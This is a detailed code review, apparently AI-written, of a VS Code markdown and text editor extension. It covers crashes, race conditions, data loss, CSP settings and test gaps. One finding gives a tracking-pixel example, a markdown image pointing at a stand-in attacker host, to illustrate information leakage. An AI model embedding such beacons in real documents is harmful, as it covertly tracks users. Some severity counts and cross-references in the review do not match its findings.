# NotNotepad -- Full End-to-End Code Review

**Date:** 2026-03-29
**Reviewer:** Claude Opus 4.6 (Senior Code Reviewer)
**Scope:** All source files in src/, webview/, test/, and config files

---

## Executive Summary

NotNotepad is a well-structured VS Code custom editor extension using Tiptap/ProseMirror for rich editing of `.md` and `.txt` files. The codebase demonstrates solid fundamentals: clean message protocol with runtime type guards, proper CSP headers, good separation between extension host and webview, and a reasonable test foundation.

However, this review identifies **5 critical issues** (including the root cause of the disabled extensions), **9 important issues**, and **12 minor issues** that should be addressed.

---

## 1. CRITICAL: Root Cause of Disabled Extensions (Typography, Placeholder, TaskList, etc.)

### Finding C1 -- Ribbon and useEditorState reference commands/state for unregistered extensions

**Files:** `webview/components/Ribbon.tsx` (lines 127, 130, 157-159), `webview/hooks/useEditorState.ts` (line 61), `webview/components/Editor.tsx` (lines 75-87)

**What's wrong:** Seven extensions are imported but commented out in `baseExtensions` (lines 75-87 of Editor.tsx):

```typescript
// Typography,
// Placeholder.configure({ ... }),
// TaskList,
// TaskItem.configure({ nested: true }),
// TextStyle,
// Color,
// Details,
```

But the Ribbon **still actively calls commands and queries state for these unregistered extensions**:

1. **Line 127:** `e.chain().toggleTaskList().run()` -- calls `toggleTaskList()` which does not exist without the TaskList extension registered. Tiptap will throw at runtime when the user clicks the Task List button.
2. **Line 130:** `e.chain().setDetails().run()` -- calls `setDetails()` which does not exist without the Details extension. Same runtime crash.
3. **Lines 157-159:** `ed.chain().setColor(e.target.value).run()` -- calls `setColor()` which requires both TextStyle and Color extensions. Without them, the color picker input triggers a runtime error on every change event.
4. **Line 159:** `editor.getAttributes('textStyle').color` -- queries attributes for an unregistered node type; this returns `{}` silently but the fallback `|| '#ffffff'` is incorrect for light themes (should be `'#000000'` or derived from CSS variables).

**useEditorState.ts line 61:** `taskList: editor.isActive('taskList')` -- this will return `false` silently (Tiptap's `isActive` is graceful for unknown types), so this is not a crash, but it's dead code.

**Root cause analysis:** The extensions were likely disabled *because* enabling them caused a cascade of errors. The most probable trigger is **the Details extension**. In Tiptap v3, `@tiptap/extension-details` requires companion extensions `@tiptap/extension-detail-summary` and `@tiptap/extension-detail-content` to be registered alongside it. Without these companions, the Details extension throws during schema compilation, which crashes the entire editor initialization. This is the most likely reason all extensions were disabled as a batch -- one crash during `useEditor()` causes a blank screen, making it hard to isolate which extension is the culprit.

**How to fix:**

1. Install the missing companion packages:
   ```
   npm install @tiptap/extension-detail-summary @tiptap/extension-detail-content
   ```
2. Register all three together:
   ```typescript
   import { Details } from '@tiptap/extension-details';
   import { DetailSummary } from '@tiptap/extension-detail-summary';
   import { DetailContent } from '@tiptap/extension-detail-content';
   // ...
   Details, DetailSummary, DetailContent,
   ```
3. Re-enable the other extensions (Typography, Placeholder, TaskList, TaskItem, TextStyle, Color) which should work independently.
4. Guard the Ribbon buttons: either disable buttons when their extension is not loaded, or conditionally render them based on a capability check like `editor.extensionManager.extensions.find(e => e.name === 'taskList')`.

---

### Finding C2 -- Race condition: skipNextUpdate flag is unreliable with multiple rapid edits

**File:** `src/NotNotepadProvider.ts` (lines 40, 83-84, 140-144)

**What's wrong:** The `skipNextUpdate` boolean flag is used to suppress the `onDidChangeTextDocument` echo after the extension applies its own edit. But this mechanism is fragile:

1. If `applyEdit` is called twice in rapid succession (user types fast, debounce fires, then Ctrl+S fires), the second edit's `skipNextUpdate = true` may already be consumed by the first `onDidChangeTextDocument` callback, leaving the second change echoed back to the webview.
2. `onDidChangeTextDocument` can fire multiple times for a single `applyEdit` call (VS Code batches and splits document changes). The flag is reset on the first fire, so subsequent fires for the same edit will leak through.

**Severity:** This can cause content flickering and cursor jumps, or in the worst case, an infinite update loop: edit -> echo -> setContent -> onUpdate -> edit -> ...

**How to fix:** Replace the boolean with a version counter or a "pending content" comparison:

```typescript
let lastAppliedContent: string | null = null;

// In the 'edit' handler:
lastAppliedContent = newContent;
await vscode.workspace.applyEdit(edit);

// In onDidChangeTextDocument:
if (lastAppliedContent !== null && document.getText() === lastAppliedContent) {
  lastAppliedContent = null;
  return;
}
lastAppliedContent = null;
```

---

### Finding C3 -- Debounce timer not flushed on editor dispose: data loss on close

**File:** `webview/components/Editor.tsx` (lines 119-124, 172-178)

**What's wrong:** When the user edits and immediately closes the editor tab (within the 300ms debounce window), the cleanup effect on line 172-178 clears the timer but **never flushes the pending content**. The last edit is silently lost.

The Ctrl+S handler (line 153) properly flushes, but there is no equivalent flush on unmount.

**How to fix:**

```typescript
// Change the cleanup effect:
useEffect(() => {
  return () => {
    if (debounceTimer.current) {
      clearTimeout(debounceTimer.current);
      // Flush pending content before unmount
      if (editor && !editor.isDestroyed) {
        const output = fileType === 'md'
          ? editor.getMarkdown()
          : editor.getText();
        onEdit(output);
      }
    }
  };
}, [editor, fileType, onEdit]);
```

Note: The dependency array must include editor/fileType/onEdit to capture current values in the cleanup closure. This changes the effect's behavior (it re-subscribes on those changes), but the alternative is to use refs for those values.

---

### Finding C4 -- `contentType: 'markdown'` passed to `useEditor` but not validated

**File:** `webview/components/Editor.tsx` (line 107)

**What's wrong:** The `contentType` option is passed as `'markdown'` when `fileType === 'md'`:

```typescript
contentType: fileType === 'md' ? 'markdown' : undefined,
```

This is a Tiptap v3 feature that requires the `@tiptap/markdown` extension to be in the extensions array. However, the `extensions` array is computed on lines 93-101 and the `Markdown` extension is correctly included for `md` files. The issue is that `useEditor` is called with the initial `extensions` value, but **if `fileType` changes after mount** (which it does -- it starts as `'md'` from useState default, then gets set to the real value by `init` message), the editor is NOT recreated with new extensions.

Looking more carefully: `useEditor` in Tiptap React does not re-create the editor when `extensions` changes. The editor is created once. So if the initial render has `fileType = 'md'` (the default), and the file is actually `.txt`, the editor will be initialized with Markdown extensions and `contentType: 'markdown'`, which will incorrectly parse plain text as markdown.

**Wait -- re-examining:** `content` starts as `''` (empty string), and `fileType` starts as `'md'`. The editor is created with markdown extensions and empty content. Then when `init` arrives, `setContent('...')` and `setFileType('txt')` fire. The `useEffect` on line 136 will call `editor.commands.setContent(textToHtml(content))` if `fileType === 'txt'`. But the editor was created with the Markdown extension -- for a `.txt` file, the Markdown extension will attempt to serialize/parse text as markdown in `getMarkdown()` calls. The `onUpdate` handler checks `fileType` at call time (line 120), so it will call `editor.getText()` for txt files, which is correct. But the Markdown extension being loaded may still interfere with paste behavior (`transformPastedText: true`) and other operations.

**Severity:** For `.txt` files, pasted markdown-like text may be transformed incorrectly. This is a latent bug that manifests as subtle content corruption for `.txt` users.

**How to fix:** Defer editor creation until `ready` is true (after `init` message is received and `fileType` is known). Render a loading state until then, then create the editor with the correct extensions.

---

### Finding C5 -- Document range off-by-one in edit replacement

**File:** `src/NotNotepadProvider.ts` (line 79)

**What's wrong:**

```typescript
edit.replace(
  document.uri,
  new vscode.Range(0, 0, document.lineCount, 0),
  newContent
);
```

`document.lineCount` is 1-based. The last line index is `document.lineCount - 1`. However, `new vscode.Range(0, 0, document.lineCount, 0)` creates a range that extends to line `document.lineCount` column 0, which VS Code clamps to the end of the document. So this **happens to work** in practice because VS Code is lenient with out-of-bounds ranges.

**However**, the idiomatic and safe pattern is:

```typescript
const fullRange = new vscode.Range(
  document.positionAt(0),
  document.positionAt(document.getText().length)
);
```

Or:
```typescript
const lastLine = document.lineCount - 1;
const fullRange = new vscode.Range(
  0, 0,
  lastLine, document.lineAt(lastLine).text.length
);
```

**Severity:** Downgraded from CRITICAL to IMPORTANT since VS Code clamps the range. But the current code is technically incorrect and could break if VS Code changes clamping behavior. It also adds a phantom trailing newline in some edge cases.

---

## 2. IMPORTANT Issues

### Finding I1 -- CSP allows `img-src https:` which is overly permissive

**File:** `src/NotNotepadProvider.ts` (line 192)

```
img-src ${webview.cspSource} https:;
```

This allows loading images from ANY https URL. While this is needed for URL-based image insertion, it creates an information disclosure vector -- a malicious markdown file with `![](https://evil.com/track?user=...)` would send a request when opened.

**How to fix:** This is a design tradeoff. Consider:
- Documenting this as a known risk
- Adding a setting to restrict img-src to specific domains
- Proxying external images through the extension host

---

### Finding I2 -- `useEditorState` fires on every transaction, causing excessive re-renders

**File:** `webview/hooks/useEditorState.ts` (lines 73-74)

```typescript
editor.on('selectionUpdate', updateState);
editor.on('transaction', updateState);
```

Every single ProseMirror transaction (including each keystroke) triggers `updateState`, which calls `setState` with a new object. Even if no values changed, React will re-render the Ribbon component and all its children because `setState` always creates a new object reference.

**How to fix:** Compare the new state with the previous state before calling setState:

```typescript
const updateState = useCallback(() => {
  if (!editor || editor.isDestroyed) { setState(defaultState); return; }
  const newState = computeState(editor);
  setState(prev => {
    // Shallow compare
    for (const key of Object.keys(newState) as (keyof EditorState)[]) {
      if (prev[key] !== newState[key]) return newState;
    }
    return prev; // same reference = no re-render
  });
}, [editor]);
```

Additionally, listening to both `selectionUpdate` AND `transaction` is redundant -- `selectionUpdate` is a subset of `transaction` events. Remove the `selectionUpdate` listener.

---

### Finding I3 -- No debounce or throttle on `useEditorState` updates

**File:** `webview/hooks/useEditorState.ts`

Related to I2. Even with shallow comparison, computing state on every transaction is wasteful. Consider using `requestAnimationFrame` to batch updates:

```typescript
const rafRef = useRef<number>();
const scheduleUpdate = useCallback(() => {
  if (rafRef.current) cancelAnimationFrame(rafRef.current);
  rafRef.current = requestAnimationFrame(updateState);
}, [updateState]);

// Then listen to 'transaction' with scheduleUpdate instead of updateState
```

---

### Finding I4 -- External content update comparison is unreliable for markdown

**File:** `webview/components/Editor.tsx` (lines 139-143)

```typescript
const currentContent = fileType === 'md'
  ? editor.getMarkdown()
  : editor.getText();

if (currentContent !== content) {
```

`editor.getMarkdown()` re-serializes the ProseMirror document to markdown. This serialization may not produce the exact same string as the original input (e.g., different heading syntax, list markers, whitespace). This means:

1. An external update with content identical to what's in the editor may fail the equality check and needlessly reset the editor (losing cursor position and undo history).
2. Conversely, content that is semantically different but serializes identically would be silently ignored.

**How to fix:** Store the last-received `content` prop value in a ref and compare against that instead:

```typescript
const lastContentRef = useRef(content);
useEffect(() => {
  if (content === lastContentRef.current) return;
  lastContentRef.current = content;
  // ... apply content to editor
}, [content, editor, fileType]);
```

---

### Finding I5 -- `supportsMultipleEditorsPerDocument: true` but no synchronization

**File:** `src/NotNotepadProvider.ts` (line 19)

The provider declares support for multiple editors on the same document, and `onDidChangeTextDocument` correctly broadcasts to all panels. However, each `resolveCustomTextEditor` call creates its own `storedFrontmatter` variable. If one editor modifies the frontmatter (via an external text editor), the other editor's `storedFrontmatter` becomes stale. On the next save from the stale editor, the old frontmatter overwrites the new one.

**How to fix:** Share frontmatter state per-document using a `Map<string, string | null>` keyed by document URI, or re-extract frontmatter from the document on every save rather than using the cached value.

---

### Finding I6 -- Frontmatter newline handling is fragile with Windows line endings

**File:** `src/FrontmatterHandler.ts` (line 22)

```typescript
const body = rest.startsWith('\r\n') ? rest.slice(2) : rest.startsWith('\n') ? rest.slice(1) : rest;
```

The `restore` method (line 29) always joins with `'\n'`:

```typescript
return body.length > 0 ? frontmatter + '\n' + body : frontmatter;
```

If the original file used `\r\n` line endings, extract strips `\r\n` but restore inserts `\n`, corrupting the line ending consistency. Over repeated save cycles, all `\r\n` between frontmatter and body becomes `\n`.

**How to fix:** Detect and preserve the original line ending style:

```typescript
static extract(raw: string): FrontmatterResult & { lineEnding: string } {
  const lineEnding = raw.includes('\r\n') ? '\r\n' : '\n';
  // ... use lineEnding in restore
}
```

---

### Finding I7 -- BubbleToolbar uses `window.prompt` for link URLs

**File:** `webview/components/BubbleToolbar.tsx` (line 39)

```typescript
const href = window.prompt('URL:');
```

`window.prompt` may not work reliably in VS Code webviews (it depends on the Electron version and webview configuration). Even if it works, it's a poor UX compared to the LinkPopover component already built for the Ribbon.

**How to fix:** Reuse the LinkPopover component or a shared link input pattern. Since the BubbleToolbar is currently disabled (commented out in Editor.tsx line 184), this is a fix-before-re-enable item.

---

### Finding I8 -- Image URL insertion has no sanitization

**File:** `webview/components/ImageDialog.tsx` (lines 37-40)

```typescript
const insertFromUrl = () => {
  if (url.trim()) {
    editor.chain().focus().setImage({ src: url.trim(), alt: '' }).run();
```

The URL is inserted directly into the editor content without validation. A `javascript:` URL or data URI could be injected. While CSP blocks `javascript:` execution, a `data:` URI could bypass the `img-src https:` CSP if it's allowed by `${webview.cspSource}`.

**How to fix:** Validate the URL scheme:

```typescript
const isValidImageUrl = (url: string) => {
  try {
    const parsed = new URL(url);
    return ['http:', 'https:'].includes(parsed.protocol);
  } catch {
    return false;
  }
};
```

---

### Finding I9 -- Unused imports in Editor.tsx

**File:** `webview/components/Editor.tsx` (lines 20-26)

Seven extension imports are present but commented out in the extensions array:

```typescript
import Typography from '@tiptap/extension-typography';
import Placeholder from '@tiptap/extension-placeholder';
import TaskList from '@tiptap/extension-task-list';
import TaskItem from '@tiptap/extension-task-item';
import { Color } from '@tiptap/extension-color';
import { TextStyle } from '@tiptap/extension-text-style';
import { Details } from '@tiptap/extension-details';
```

Tree shaking should eliminate these from the bundle, but they add confusion and will trigger linter warnings. Either re-enable them (after fixing C1) or remove them.

---

## 3. MINOR Issues

### Finding M1 -- `editor.css` imported twice

**File:** `webview/App.tsx` (line 8) and `webview/components/Editor.tsx` (line 28)

Both files import `'./styles/editor.css'` / `'../styles/editor.css'`. Vite deduplicates CSS imports, so this causes no runtime issue, but it's confusing.

**How to fix:** Remove the import from `Editor.tsx` since `App.tsx` already imports it.

---

### Finding M2 -- `Icon` component in Ribbon.tsx is defined but never used

**File:** `webview/components/Ribbon.tsx` (lines 15-20)

The `Icon` helper component is defined but all icons use inline SVG in the `icons` object instead.

**How to fix:** Remove the unused `Icon` component.

---

### Finding M3 -- Color picker default value is hardcoded to white

**File:** `webview/components/Ribbon.tsx` (line 159)

```typescript
value={editor.getAttributes('textStyle').color || '#ffffff'}
```

On light themes, the default text color is black, not white. This means the color picker shows white even when text is black.

**How to fix:** Use a CSS variable or detect the theme:

```typescript
value={editor.getAttributes('textStyle').color || 'var(--vscode-editor-foreground)'}
```

Note: HTML color inputs may not accept CSS variables. A better approach is to read the computed style or default to `'#d4d4d4'` for dark / `'#1e1e1e'` for light based on the theme.

---

### Finding M4 -- `textToHtml` does not handle carriage returns

**File:** `webview/components/Editor.tsx` (lines 30-37)

```typescript
function textToHtml(text: string): string {
  return text
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .split('\n')
    .map(line => `<p>${line || '<br>'}</p>`)
    .join('');
}
```

If the text contains `\r\n` (Windows line endings), each `<p>` will contain a trailing `\r` character, which may render as unexpected whitespace.

**How to fix:** Add `.replace(/\r\n/g, '\n')` before splitting, or split on `/\r?\n/`.

---

### Finding M5 -- No keyboard accessibility for table picker cells

**File:** `webview/components/TablePicker.tsx`

The table picker grid uses `<div>` elements with `onClick` handlers but no `tabIndex`, `role`, or keyboard event handlers. Users who rely on keyboard navigation cannot use the table picker.

**How to fix:** Add `role="button"`, `tabIndex={0}`, and `onKeyDown` handlers to the grid cells.

---

### Finding M6 -- `onEditorReady` can fire with a stale editor reference

**File:** `webview/components/Editor.tsx` (lines 129-133)

```typescript
useEffect(() => {
  if (editor && onEditorReady) {
    onEditorReady(editor);
  }
}, [editor, onEditorReady]);
```

If `onEditorReady` changes identity (which it does because `setEditorInstance` from `useState` is stable, but other callers might not be), this effect re-fires. This is fine with the current usage but is a latent issue if the callback is not memoized.

---

### Finding M7 -- Integration test runner does not properly discover test files

**File:** `test/integration/runTests.ts` (line 8)

```typescript
const extensionTestsPath = path.resolve(__dirname, './');
```

This points to the directory containing `runTests.js` itself. The `@vscode/test-electron` runner expects a path to a test entry point file (like `index.js` that uses `glob` to find `*.test.js` files). Without an `index.ts`/`index.js` file exporting a `run` function, the integration tests likely do not execute.

**How to fix:** Create a `test/integration/index.ts` that exports a `run()` function using the Mocha test runner pattern:

```typescript
import * as path from 'path';
import Mocha from 'mocha';
import { glob } from 'glob';

export async function run(): Promise<void> {
  const mocha = new Mocha({ ui: 'tdd' });
  const testsRoot = path.resolve(__dirname);
  const files = await glob('**/*.test.js', { cwd: testsRoot });
  files.forEach(f => mocha.addFile(path.resolve(testsRoot, f)));
  return new Promise((resolve, reject) => {
    mocha.run(failures => failures > 0 ? reject(new Error(`${failures} tests failed`)) : resolve());
  });
}
```

---

### Finding M8 -- No test coverage for webview components

**Files:** `test/unit/*.test.ts`

The unit tests cover `FrontmatterHandler`, `ImageHandler`, `protocol` type guards, and markdown fixture round-trips. There are no tests for any React components (Editor, Ribbon, BubbleToolbar, etc.) or the `useEditorState` hook.

**Critical untested paths:**
- The debounce + flush logic in Editor.tsx
- External content update flow (content prop changes)
- Popover open/close behavior
- Ribbon command dispatch
- The textToHtml function

**How to fix:** Add vitest tests using `@testing-library/react` and a Tiptap mock/stub. At minimum, unit test `textToHtml` since it's a pure function.

---

### Finding M9 -- `contentType` option may not exist in Tiptap v3 `useEditor`

**File:** `webview/components/Editor.tsx` (line 107)

```typescript
contentType: fileType === 'md' ? 'markdown' : undefined,
```

The `contentType` property on `useEditor` options is not part of the stable Tiptap v3 API in all versions. If using an older v3 release, this property may be silently ignored, causing the markdown content to be interpreted as HTML.

**How to fix:** Verify against the installed `@tiptap/react` version. If `contentType` is not supported, pass content through the Markdown extension's parser manually before passing to `useEditor`.

---

### Finding M10 -- `vite.config.ts` uses non-hashed filenames

**File:** `vite.config.ts` (lines 13-15)

```typescript
entryFileNames: 'assets/[name].js',
chunkFileNames: 'assets/[name].js',
assetFileNames: 'assets/[name].[ext]',
```

This is intentional (the HTML template in `getHtmlForWebview` references `index.js` and `index.css` by name). This is fine for a VS Code extension where cache busting is not needed.

No action needed -- just noting the design decision.

---

### Finding M11 -- `esbuild.js` does not minify for production

**File:** `esbuild.js` (line 15)

```javascript
minify: false,
```

The extension host bundle is not minified. For a VS Code extension, this is acceptable for debugging but should be toggled for production builds.

**How to fix:** Add a `--production` flag or use `process.env.NODE_ENV`.

---

### Finding M12 -- Missing `font-src` in CSP

**File:** `src/NotNotepadProvider.ts` (line 192)

The CSP does not include `font-src`. If any extension (e.g., KaTeX for Mathematics) requires loading fonts, it will be blocked. Currently KaTeX is in dependencies but not in the extensions array, so this is a future concern.

**How to fix:** Add `font-src ${webview.cspSource};` to the CSP when enabling the Mathematics extension.

---

## 4. Architecture Assessment

### Strengths

1. **Clean protocol layer** -- The `shared/protocol.ts` with discriminated unions and runtime type guards is excellent. Both sides validate messages, preventing undefined behavior from malformed messages.

2. **Proper CSP** -- The nonce-based script loading with restrictive default-src is correct and secure.

3. **Good build separation** -- Using esbuild for the Node.js extension host and Vite for the React webview is the right approach. The tsconfig split (base/ext/web) is clean.

4. **Frontmatter preservation** -- The decision to strip and re-attach frontmatter rather than sending it to the editor prevents accidental modification of metadata.

5. **retainContextWhenHidden: true** -- Correct choice for an editor that maintains state.

### Weaknesses

1. **No error boundaries** -- The React app has no error boundary. If any component throws (e.g., Tiptap extension crash), the entire webview goes blank with no recovery path. Add a React error boundary around `<Editor>`.

2. **No loading/error states for image operations** -- The image file picker flow (extension host copies file, sends message back) has no loading indicator or timeout. If the copy fails silently, the dialog stays open with no feedback.

3. **Tight coupling between Ribbon and extension list** -- The Ribbon hardcodes buttons for all possible extensions. If an extension is disabled, the button still renders and crashes on click (see C1). Consider a capability-based approach where buttons check if their extension is available.

---

## 5. Markdown Round-Trip Risks

| Scenario | Risk Level | Details |
|----------|-----------|---------|
| Frontmatter round-trip | Low | Well-tested, works correctly for LF. Fails subtly for CRLF (see I6). |
| HTML in markdown | Medium | `Markdown.configure({ html: false })` strips HTML blocks. If a user's .md file contains raw HTML (common in GitHub READMEs), it will be lost on save. |
| Table alignment | Medium | Tiptap's table-to-markdown serialization may not preserve column alignment syntax (`:---:`, `---:`) from the original markdown. |
| Link titles | Low | Link titles `[text](url "title")` may not round-trip through Tiptap's link extension. |
| Nested blockquotes | Low | Deep nesting (`> > > text`) may flatten on re-serialization. |
| Hard line breaks | Medium | Trailing double-spaces for hard breaks may be lost in the HTML->Markdown conversion. |
| Empty file | Low | Empty .md files work (tested). Empty .txt files should also work since `textToHtml('')` produces `<p><br></p>`. |

---

## 6. Security Assessment

| Area | Status | Notes |
|------|--------|-------|
| CSP headers | Good | Nonce-based scripts, no unsafe-eval |
| Script injection | Good | `'unsafe-inline'` is in style-src (needed for Tiptap) but not in script-src |
| Image loading | Caution | `img-src https:` allows tracking pixels (see I1) |
| Link URLs | Caution | No validation on user-entered URLs in LinkPopover (see I8) |
| Message validation | Good | Runtime type guards on both sides |
| Local file access | Good | `localResourceRoots` properly scoped to dist/webview |
| Input sanitization | Good | `textToHtml` escapes `&`, `<`, `>` |

---

## 7. Test Coverage Gap Analysis

| Component | Unit Tests | Integration Tests | Gap |
|-----------|-----------|------------------|-----|
| FrontmatterHandler | Yes (thorough) | N/A | CRLF cases missing |
| ImageHandler | Yes (basic) | N/A | Windows path separators not tested |
| Protocol type guards | Yes (thorough) | N/A | -- |
| Markdown round-trip | Yes (fixture-based) | N/A | No table/image/task list fixtures |
| Editor.tsx | No | No | **Critical gap** -- debounce, flush, external update |
| Ribbon.tsx | No | No | Command dispatch, state reflection |
| useEditorState | No | No | State computation correctness |
| NotNotepadProvider | No | Partial | Message handling, edit flow |
| Extension activation | N/A | Yes (basic) | -- |
| Theme handling | N/A | Yes (minimal) | No actual theme switch test |

**Priority test additions:**
1. Unit test `textToHtml` (pure function, easy to test)
2. Unit test debounce flush behavior (mock timers)
3. Integration test for the edit round-trip (webview -> extension -> document)
4. Frontmatter round-trip with CRLF line endings
5. ImageHandler tests with Windows-style backslash paths

---

## 8. Summary of Findings

| Severity | Count | Key Items |
|----------|-------|-----------|
| CRITICAL | 5 | Disabled extensions root cause (C1), race condition (C2), data loss on close (C3), wrong extensions for txt files (C4), range off-by-one (C5 -- downgraded to IMPORTANT) |
| IMPORTANT | 9 | CSP img-src (I1), excessive re-renders (I2/I3), unreliable content comparison (I4), multi-editor frontmatter (I5), CRLF corruption (I6), BubbleToolbar prompt (I7), URL sanitization (I8), unused imports (I9) |
| MINOR | 12 | Duplicate CSS import (M1), unused Icon component (M2), color picker default (M3), CR handling (M4), accessibility (M5), stale callback (M6), test runner (M7), no component tests (M8), contentType API (M9), non-hashed filenames (M10), no minification (M11), missing font-src (M12) |

### Recommended Priority Order

1. **Fix C1** -- Install detail-summary/detail-content companions, re-enable all 7 extensions, guard Ribbon buttons
2. **Fix C3** -- Flush debounce on unmount to prevent data loss
3. **Fix C4** -- Defer editor creation until fileType is known
4. **Fix C2** -- Replace boolean flag with content comparison
5. **Fix I2/I3** -- Optimize useEditorState to reduce re-renders
6. **Fix I6** -- Preserve CRLF line endings in frontmatter round-trip
7. **Fix I8** -- Validate image URLs
8. **Add tests** -- textToHtml, debounce flush, CRLF frontmatter

---

*Review completed 2026-03-29. All findings are based on static analysis of the source code.*
